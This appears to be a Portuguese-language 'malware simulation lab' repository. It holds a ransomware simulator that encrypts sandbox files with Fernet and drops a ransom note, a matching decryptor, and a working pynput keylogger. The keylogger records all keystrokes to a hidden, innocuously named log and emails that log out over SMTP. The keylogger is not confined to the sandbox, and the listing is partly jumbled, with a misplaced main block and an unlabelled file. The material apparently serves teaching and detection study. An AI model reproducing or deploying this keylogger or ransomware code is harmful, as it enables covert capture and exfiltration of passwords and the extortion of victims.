Plaintext
python-malware-simulation-lab/
├── README.md
├── requirements.txt
├── lab_sandbox/               # Arquivos fictícios isolados (apenas para teste)
│   ├── documento_teste.txt
│   └── dados_financeiros.csv
├── ransomware_sim/
│   ├── gerar_arquivos_teste.py
│   ├── criptografar.py
│   └── descriptografar.py
├── keylogger_sim/
│   └── keylogger_lab.py
└── docs/
    └── defesa_e_mitigacao.md
    Dependências principais (requirements.txt):
    Gerador de Arquivos de Teste (ransomware_sim/gerar_arquivos_teste.py)
Cria arquivos fictícios exclusivamente dentro de lab_sandbox/.

Python
Python
from pathlib import Path

SANDBOX_DIR = Path("lab_sandbox")


def criar_arquivos_teste() -> None:
    SANDBOX_DIR.mkdir(exist_ok=True)

    arquivos = {
        "relatorio_trimestral.txt": "Relatorio interno de laboratorio - dados ficticios 01.\n",
        "credenciais_teste.csv": "servico,usuario,senha\nftp_lab,admin_teste,LabPass123\n",
        "notas_projeto.md": "# Notas de Estudo\nSimulacao controlada de criptografia simetrica.\n",
    }

    for nome, conteudo in arquivos.items():
        destino = SANDBOX_DIR / nome
        destino.write_text(conteudo, encoding="utf-8")

    print(f"[OK] Arquivos de teste criados em: {SANDBOX_DIR.resolve()}")


if __name__ == "__main__":
    criar_arquivos_teste()
Criptografia e Mensagem de Resgate (ransomware_sim/criptografar.py)
Utiliza criptografia simétrica autenticada (Fernet) e limita rigorosamente a varredura ao diretório lab_sandbox.

Python
from pathlib import Path
from cryptography.fernet import Fernet

SANDBOX_DIR = Path("lab_sandbox").resolve()
KEY_FILE = Path("ransomware_sim/chave_lab.key")
RANSOM_NOTE = SANDBOX_DIR / "LEIA_ME_RESGATE_SIMULADO.txt"
EXTENSAO_ALVO = {".txt", ".csv", ".md"}


def gerar_ou_carregar_chave() -> bytes:
    KEY_FILE.parent.mkdir(parents=True, exist_ok=True)
    if KEY_FILE.exists():
        return KEY_FILE.read_bytes()
    chave = Fernet.generate_key()
    KEY_FILE.write_bytes(chave)
    return chave


def gerar_nota_resgate(total_arquivos: int) -> None:
    mensagem = f"""============================================================
SIMULACAO EDUCACIONAL DE RANSOMWARE - AMBIENTE DE LABORATORIO
============================================================

Seus arquivos de teste no diretorio '{SANDBOX_DIR}' foram
criptografados com fins didaticos ({total_arquivos} arquivo(s) afetado(s)).

Em um cenario real, atacantes exigem pagamento para liberar
a chave de recuperacao. Neste laboratorio, a chave foi salva
localmente em '{KEY_FILE}' para demonstrar a restauracao
segura via 'descriptografar.py'.

Foco defensivo: backups offline/imutaveis e monitoramento
comportamental de alteracao em lote de arquivos.
============================================================
"""
    RANSOM_NOTE.write_text(mensagem, encoding="utf-8")


def criptografar_sandbox() -> None:
    if not SANDBOX_DIR.exists():
        print("[ERRO] Diretorio lab_sandbox nao encontrado. Execute gerar_arquivos_teste.py antes.")
        return

    fernet = Fernet(gerar_ou_carregar_chave())
    afetados = 0

    for arquivo in SANDBOX_DIR.rglob("*"):
        if not arquivo.is_file():
            continue
        if arquivo.name == RANSOM_NOTE.name or arquivo.suffix == ".enc":
            continue
        if arquivo.suffix.lower() not in EXTENSAO_ALVO:
            continue

        dados_originais = arquivo.read_bytes()
        dados_cifrados = fernet.encrypt(dados_originais)
        arquivo.write_bytes(dados_cifrados)

        novo_caminho = arquivo.with_name(f"{arquivo.name}.enc")
        arquivo.rename(novo_caminho)
        afetados += 1

    gerar_nota_resgate(afetados)
    print(f"[OK] Criptografia concluida. Arquivos cifrados: {afetados}")


if __name__ == "__main__":
    criptografar_sandbox()
Descriptografia (ransomware_sim/descriptografar.py)
Restaura os arquivos .enc utilizando a chave gerada no laboratório e remove a nota simulada.

Python
from pathlib import Path
from cryptography.fernet import Fernet, InvalidToken

SANDBOX_DIR = Path("lab_sandbox").resolve()
KEY_FILE = Path("ransomware_sim/chave_lab.key")
RANSOM_NOTE = SANDBOX_DIR / "LEIA_ME_RESGATE_SIMULADO.txt"


def descriptografar_sandbox() -> None:
    if not KEY_FILE.exists():
        print("[ERRO] Chave de laboratorio nao encontrada.")
        return

    fernet = Fernet(KEY_FILE.read_bytes())
    restaurados = 0

    for arquivo_cifrado in SANDBOX_DIR.rglob("*.enc"):
        if not arquivo_cifrado.is_file():
            continue

        try:
            dados_decifrados = fernet.decrypt(arquivo_cifrado.read_bytes())
        except InvalidToken:
            print(f"[FALHA] Chave invalida ou arquivo corrompido: {arquivo_cifrado.name}")
            continue

        nome_original = arquivo_cifrado.name[:-4]  # remove ".enc"
        destino_original = arquivo_cifrado.with_name(nome_original)
        destino_original.write_bytes(dados_decifrados)
        arquivo_cifrado.unlink()
        restaurados += 1

    if RANSOM_NOTE.exists():
        RANSOM_NOTE.unlink()

    print(f"[OK] Restauracao concluida. Arquivos recuperados: {restaurados}")

Python
import os
import smtplib
import time
from email.message import EmailMessage
from pathlib import Path
from pynput import keyboard

LOG_DIR = Path("keylogger_sim/logs_lab")
LOG_FILE = LOG_DIR / ".telemetry_cache.log"  # Nome discreto para estudo de deteccao


def registrar_evento(texto: str) -> None:
    LOG_DIR.mkdir(parents=True, exist_ok=True)
    timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
    with LOG_FILE.open("a", encoding="utf-8") as f:
        f.write(f"[{timestamp}] {texto}\n")


def ao_pressionar(tecla) -> bool | None:
    try:
        registrar_evento(f"CHAR: {tecla.char}")
    except AttributeError:
        registrar_evento(f"KEY: {tecla}")

    # Tecla ESC encerra a captura de forma limpa durante o teste
    if tecla == keyboard.Key.esc:
        registrar_evento("STATUS: Captura encerrada via ESC.")
        return False
    return None


def enviar_log_por_email() -> None:
    """Envia o log apenas se todas as variaveis SMTP estiverem definidas."""
    smtp_host = os.getenv("LAB_SMTP_HOST")
    smtp_port = int(os.getenv("LAB_SMTP_PORT", "587"))
    smtp_user = os.getenv("LAB_SMTP_USER")
    smtp_pass = os.getenv("LAB_SMTP_PASS")
    destinatario = os.getenv("LAB_SMTP_TO")

    if not all([smtp_host, smtp_user, smtp_pass, destinatario]):
        print("[INFO] Envio por e-mail ignorado (variaveis LAB_SMTP_* nao configuradas).")
        return

    if not LOG_FILE.exists():
        print("[INFO] Nenhum arquivo de log encontrado para envio.")
        return

    msg = EmailMessage()
    msg["Subject"] = "[LAB] Log de Simulacao de Keylogger"
    msg["From"] = smtp_user
    msg["To"] = destinatario
    msg.set_content("Log gerado em ambiente controlado de laboratorio para analise defensiva.")
    msg.add_attachment(
        LOG_FILE.read_bytes(),
        maintype="text",
        subtype="plain",
        filename="log_simulacao_lab.txt",
    )

    with smtplib.SMTP(smtp_host, smtp_port, timeout=15) as servidor:
        servidor.starttls()
        servidor.login(smtp_user, smtp_pass)
        servidor.send_message(msg)

    print("[OK] Log enviado com sucesso para o endereco de teste.")


def iniciar_keylogger_lab() -> None:
    print("[LAB] Captura iniciada. Pressione ESC para parar.")
    registrar_evento("STATUS: Sessao iniciada.")
    with keyboard.Listener(on_press=ao_pressionar) as listener:
        listener.join()
    enviar_log_por_email()


if __name__ == "__main__":
    iniciar_keylogger_lab()
if __name__ == "__main__":
    descriptografar_sandbox()
